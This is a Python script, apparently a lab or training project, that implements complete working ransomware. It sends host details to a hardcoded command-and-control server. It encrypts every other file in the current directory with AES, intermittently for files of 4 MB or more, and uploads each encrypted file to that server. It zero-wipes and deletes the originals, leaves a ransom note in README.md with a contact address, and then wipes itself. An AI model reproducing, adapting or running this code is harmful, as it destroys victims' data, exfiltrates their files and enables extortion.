from cryptography.hazmat.primitives.asymmetric import padding as rsa_padding
from cryptography.hazmat.primitives import serialization, hashes
from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
from cryptography.hazmat.primitives import padding as aes_padding
from cryptography.hazmat.backends import default_backend
import os, requests
import platform, socket, struct

# Header starting bytes
MAGIC = b'ITCR'

# Modes definition
MODE_FULL = 0
MODE_INTERMITTENT = 1

# Max dimension for full encryption
_4_MB = 1024 * 1024 * 4

# C2 server
BASE_URL = 'http://172.24.70.143:5000'

# Extension to be appended to files
ENCRYPTED_EXTENSION = '.fasc'

# Hardcoded key to encrypt AES material
C2_SERVER_RSA_PUBLIC_KEY = """\
-----BEGIN PUBLIC KEY-----
MIICIjANBgkqhkiG9w0BAQEFAAOCAg8AMIICCgKCAgEA6WR48DDGgdmYgV+j09kT
T+XTSk1QTAQPyle/B0bHf3ULJrbVhOlRlGGXB9Q5szzLRulp/tN2oBeOBJ6Bw9YT
jbWWFKMy+773H8MqvKHa79riNYngwtfubbTpV1voVfXmcNDu+s8wMqXsJKUIRPbU
+fvKXq0w3d0vQrXM1LOZnEUtEeeldl2jcNdukNGG9R3wrmB0xdRauXtKJ2/0e9vW
RvglLjEKWGol8BhXFw8pKXA5zpuBr+KhD9G66YxV4LNOGJkddIxSr6hhOLKM3fB6
/atCivO55pTV5sagiaMkAT1cKMc4t1w8QRZEn/MJHZkI40vFW1Fk3NfokjpPSEvr
XwrXtswOulF5R6Ggbtos2FvRFRg+LpyZgikPtzyH60xYNTgHQYuSkDDSPQ+ywYi8
kDgku7b3VCCg7y3owjaNVPpC0OlnAqg+HYPD3tHrKWcF9+K6LjP72OAsOICyxbpG
Hqvd/IrX9W6JBm0aBBc5GW/BqiKNP82Y63iL+LTeBiJeSSVOzZkTVvFS+KVLTwYw
iPhh+RjbBMhIdbki8hvZabn8nEM2usiEf72FMadGifQzzsdeWcCIXubeyUVakLUl
CiB7HMmbGYjZPvY09BcP7C72mUM7iPRpq8mMcuXRLj/J3mjhayVNTZr/HQPUeKWz
i2VRksXN79XbvyjA260/ZfcCAwEAAQ==
-----END PUBLIC KEY-----
"""

# README.md content
RANSOM_MESSAGE = """\
🎯 Oops! We've Got Your Files 🎯

All your precious files have been securely encrypted using top-tier military-grade algorithms (AES-256 + RSA-4096). 
Yeah, we take our job seriously — probably more seriously than your antivirus did.

But hey, don't panic! We're not monsters. Your data isn't lost... it's just *temporarily unavailable* — like your Wi-Fi when the router decides to nap.

To regain access to your files, kindly reach out to our friendly data recovery team at: fasc@protonmail.com  
(We promise they don't bite — unless provoked.)

🔒 IMPORTANT:
- Do NOT rename, edit, or try DIY decryption tricks.
- Doing so might turn your files into permanent digital dust. Not even we can fix that mess.

Time's ticking, hero. Let's make a deal and bring your files back to life.
"""

# Retrives infos on vicitm system and sends them to C2
def get_system_info():
    try:
        info = {
            "hostname": socket.gethostname(),
            "ip_address": socket.gethostbyname(socket.gethostname()),
            "platform": platform.system(),
            "platform_release": platform.release(),
            "platform_version": platform.version(),
            "architecture": platform.machine(),
            "processor": platform.processor(),
        }
        response = requests.post(f"{BASE_URL}/info", json=info)
    except Exception as e:
        return None


# Setup AES encryption with a random key and IV
def aes_setup():
    aes_key = os.urandom(32)
    iv = os.urandom(16)
    backend = default_backend()
    cipher = Cipher(algorithms.AES(aes_key), modes.CBC(iv), backend=backend)
    return aes_key, iv, cipher


# Utility to encrypt data using AES CBC algorithm
def encrypt_cbc(cipher, plaintext):
    padder = aes_padding.PKCS7(128).padder()
    padded_data = padder.update(plaintext) + padder.finalize()
    encryptor = cipher.encryptor()
    ciphertext = encryptor.update(padded_data) + encryptor.finalize()
    return ciphertext


# Connect to the C2 server and send the AES key and IV
def send_key(aes_key, iv):
    print("[Ransom] Sending AES key and IV to C2 server...")
    try:
        public_key = serialization.load_pem_public_key(C2_SERVER_RSA_PUBLIC_KEY.encode('utf-8'))

        encrypted_aes_key = public_key.encrypt(
            aes_key,
            rsa_padding.OAEP(
                mgf=rsa_padding.MGF1(algorithm=hashes.SHA256()),
                algorithm=hashes.SHA256(),
                label=None
            )
        )

        encrypted_iv = public_key.encrypt(
            iv,
            rsa_padding.OAEP(
                mgf=rsa_padding.MGF1(algorithm=hashes.SHA256()),
                algorithm=hashes.SHA256(),
                label=None
            )
        )

        headers = {'Content-Type': 'application/octet-stream'}
        response = requests.post(BASE_URL + '/key', data=encrypted_aes_key, headers=headers)
        response = requests.post(BASE_URL + '/iv', data=encrypted_iv, headers=headers)

    except Exception as e:
        print(f"[Ransom] Failed to send key: {e}")



# Define a secure delete function that overwrites the file with zeros
def secure_delete(filepath, passes=1):
    if not os.path.isfile(filepath):
        raise ValueError("File not found")

    length = os.path.getsize(filepath)
    with open(filepath, 'ba+', buffering=0) as f:
        for _ in range(passes):
            f.seek(0)
            f.write(b'\x00' * length)
            f.flush()
            os.fsync(f.fileno())
    os.remove(filepath)



# Implement intermittent encryption on files >= 4 MB
def encrypt_intermittent(cipher, plaintext):

    # Get plaintext size
    size = len(plaintext)

    # Option 0: full mode
    if size <= _4_MB:
        ciphertext = encrypt_cbc(cipher, plaintext)
        header = MAGIC + struct.pack("B", MODE_FULL)
        return header + ciphertext

    print("[Ransom] File too large, applying intermittent encryption...")

    # Option 1: intermittent encryption
    quarter = size // 4

    # Split the plaintext
    part1 = plaintext[:quarter]
    part2 = plaintext[quarter:2 * quarter]
    part3 = plaintext[2 * quarter:3 * quarter]
    part4 = plaintext[3 * quarter:]

    # Encrypt 1st and 3rd quarter
    encrypted_first = encrypt_cbc(cipher, part1)
    encrypted_third = encrypt_cbc(cipher, part3)

    # Compute lengths to put in the header
    len_first = len(encrypted_first)
    len_second = len(part2)
    len_third = len(encrypted_third)

    # Create header
    header = MAGIC + struct.pack("<BIII", MODE_INTERMITTENT, len_first, len_second, len_third)

    # Compose final file
    return (
        header +
        encrypted_first +
        part2 +
        encrypted_third +
        part4
    )


# Encrypt a file using AES-GCM and save it with the encrypted extension
def core_function(filepath, cipher):

    # Compute filenames
    filename = os.path.basename(filepath)
    new_filepath = filepath + ENCRYPTED_EXTENSION
    print(f"[Ransom] Encrypting {filename}...")

    try:
        # Read from file
        with open(filepath, "rb") as f:
            plaintext = f.read()

        # Ecrypt
        ciphertext = encrypt_intermittent(cipher, plaintext)

        # Save ciphered file
        with open(new_filepath, "wb") as f:
            f.write(ciphertext)

        # Send to C2
        headers = {'Content-Type': 'application/octet-stream', 'X-Filename': filename}
        response = requests.post(BASE_URL + '/upload', data=ciphertext, headers=headers)

        # Memory cleanup
        secure_delete(filepath)

        print(f"[Ransom] {filename} -> {filename + ENCRYPTED_EXTENSION}")
    except Exception as e:
        print(f"[Ransom] Could not encrypt {filename}: {e}")




# Generate a ransom message file in the target directory
def gen_ransom_message(directory):
    print("[Ransom] Generating ransom message...")
    ransom_path = os.path.join(directory, "README.md")
    with open(ransom_path, "w") as f:
        f.write(RANSOM_MESSAGE)
    print(f"[Ransom] Generated ransom message: {ransom_path}")



# Remove this script file with zeroization
def autoremove():
    print("[Ransom] Autodestruction initiated...")
    script_path = os.path.realpath(__file__)
    try:
        secure_delete(script_path)
        print(f"[Ransom] Goodbye! :)")
    except Exception:
        pass



if __name__ == "__main__":

    # Send infected machine infos
    get_system_info()

    # Get current directory
    directory = os.getcwd()

    # Initialize AES cipher
    aes_key, iv, cipher = aes_setup()

    # Send AES key and IV, encrypted with C2's RSA public key
    send_key(aes_key, iv)

    # Read directory, excluding this script
    file_list = os.listdir(directory)
    file_list.remove(os.path.basename(__file__))

    # Encrypt and remove each file, sending it to C2
    for filename in file_list:
        filepath = os.path.join(directory, filename)
        if os.path.isfile(filepath) and not filename.endswith(ENCRYPTED_EXTENSION):
            core_function(filepath, cipher)

    # Teardown
    gen_ransom_message(directory)
    autoremove()